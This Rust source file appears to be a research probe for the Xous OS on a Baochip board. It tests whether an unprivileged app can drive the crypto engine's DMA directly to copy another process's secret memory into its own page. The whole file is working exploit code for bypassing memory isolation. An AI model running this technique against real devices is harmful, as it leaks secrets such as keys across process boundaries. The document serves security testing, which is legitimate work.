//! Can an app use the crypto engine's DMA (SCE DMA) to read memory it doesn't own?
//!
//! No service claims the SCE registers in the dabao image, and its clock is on (clocks.rs:
//! HCLKGR "sce on"). Per the public RTL (baochip-1x rtl/modules/crypto_top/rtl):
//!   - scedma.sv: the general channel ("xch") copies between an AXI address and a segment of
//!     the SCE's internal RAM; func 0 = AXI -> segment, func 1 = segment -> AXI; start by
//!     writing 0xa5 to SFR_SCHSTART_AR.
//!   - scedma_amba.sv: the AXI address is `axstart + 4*i`, unchecked in every mode.
//!   - sce.sv / scedma_ac.sv: segment access rules apply only in secure mode (scemode[1]).
//!
//! Test: copy 8 words from the console's secret into the PKE input segment (PIB, unused
//! here), then from PIB into a page the probe owns. The only AXI write lands in that page.

use std::time::{Duration, Instant};

use utralib::*;
use xous::{MemoryAddress, MemoryFlags, PID};

use crate::phys::{flush_dcache, hex, own_page, read_words, translate};
use crate::{Hit, Report, say};

const SEGID_PIB: u32 = 9;
const XCH_START: u32 = 0xa5;
const FUNC_AXI_TO_SEG: u32 = 0;
const FUNC_SEG_TO_AXI: u32 = 1;
const N_WORDS: u32 = 8;

fn map(addr: usize) -> Result<xous::MemoryRange, xous::Error> {
    xous::map_memory(MemoryAddress::new(addr), None, 4096, MemoryFlags::R | MemoryFlags::W)
}

/// Runs one general-channel transfer and waits for the engine to go idle.
fn transfer(dma: &mut CSR<u32>, glb: &CSR<u32>, func: u32, axi: u32) -> (bool, u32) {
    dma.wo(utra::scedma::SFR_XCH_FUNC, func);
    dma.wo(utra::scedma::SFR_XCH_OPT, 0); // single-beat AXI, no transforms
    dma.wo(utra::scedma::SFR_XCH_AXSTART, axi);
    dma.wo(utra::scedma::SFR_XCH_SEGID, SEGID_PIB);
    dma.wo(utra::scedma::SFR_XCH_SEGSTART, 0);
    dma.wo(utra::scedma::SFR_XCH_TRANSIZE, N_WORDS);
    dma.wo(utra::scedma::SFR_SCHSTART_AR, XCH_START);
    let deadline = Instant::now() + Duration::from_millis(50);
    // let the start propagate before sampling busy
    std::thread::sleep(Duration::from_millis(1));
    while Instant::now() < deadline {
        if glb.r(utra::sce_glbsfr::SFR_SRBUSY) == 0 {
            return (true, glb.r(utra::sce_glbsfr::SFR_FRERR));
        }
    }
    (false, glb.r(utra::sce_glbsfr::SFR_FRERR))
}

pub fn run(r: &mut Report, target_pid: Option<PID>, target_va: u32) {
    say!(r, "== sce: crypto engine DMA, driven directly ==");
    let Some(target_pa) = translate(r, target_pid, target_va) else { return };

    let (glb_page, dma_page) = match (map(HW_SCE_GLBSFR_BASE), map(HW_SCEDMA_BASE)) {
        (Ok(g), Ok(d)) => (g, d),
        (g, d) => {
            say!(r, "  map SCE registers: refused (global {:?}, dma {:?})", g.as_ref().err(), d.as_ref().err());
            if let Ok(g) = g {
                xous::unmap_memory(g).ok();
            }
            if let Ok(d) = d {
                xous::unmap_memory(d).ok();
            }
            return;
        }
    };
    let glb = CSR::new(glb_page.as_mut_ptr() as *mut u32);
    let mut dma = CSR::new(dma_page.as_mut_ptr() as *mut u32);
    // word 0 of the global block is the mode register (0 = normal, bit 1 = secure)
    let scemode = unsafe { (glb_page.as_ptr() as *const u32).read_volatile() } & 3;
    let busy = glb.r(utra::sce_glbsfr::SFR_SRBUSY);
    say!(r, "  map SCE global + DMA registers: granted; scemode={} busy={:x}", scemode, busy);
    if busy != 0 {
        say!(r, "  SCE busy, someone else is using it; not touching it");
        xous::unmap_memory(dma_page).ok();
        xous::unmap_memory(glb_page).ok();
        return;
    }

    let Some((dst, dst_pa)) = own_page() else {
        say!(r, "  could not set up own page");
        return;
    };
    flush_dcache();
    let src = target_pa & !3;
    let (in_done, in_err) = transfer(&mut dma, &glb, FUNC_AXI_TO_SEG, src);
    let (out_done, out_err) = transfer(&mut dma, &glb, FUNC_SEG_TO_AXI, dst_pa);
    flush_dcache();
    let words = read_words(&dst, N_WORDS as usize);
    say!(
        r,
        "  {:08x} -> PIB segment: {} (err {:x}); PIB -> own page {:08x}: {} (err {:x})",
        src,
        if in_done { "done" } else { "timeout" },
        in_err,
        dst_pa,
        if out_done { "done" } else { "timeout" },
        out_err
    );
    say!(r, "  copied: {}", hex(&words));
    let mut h = Hit { addr: src, words: [0; 8] };
    h.words.copy_from_slice(&words);
    r.hits.push(h);

    xous::unmap_memory(dst).ok();
    xous::unmap_memory(dma_page).ok();
    xous::unmap_memory(glb_page).ok();
}
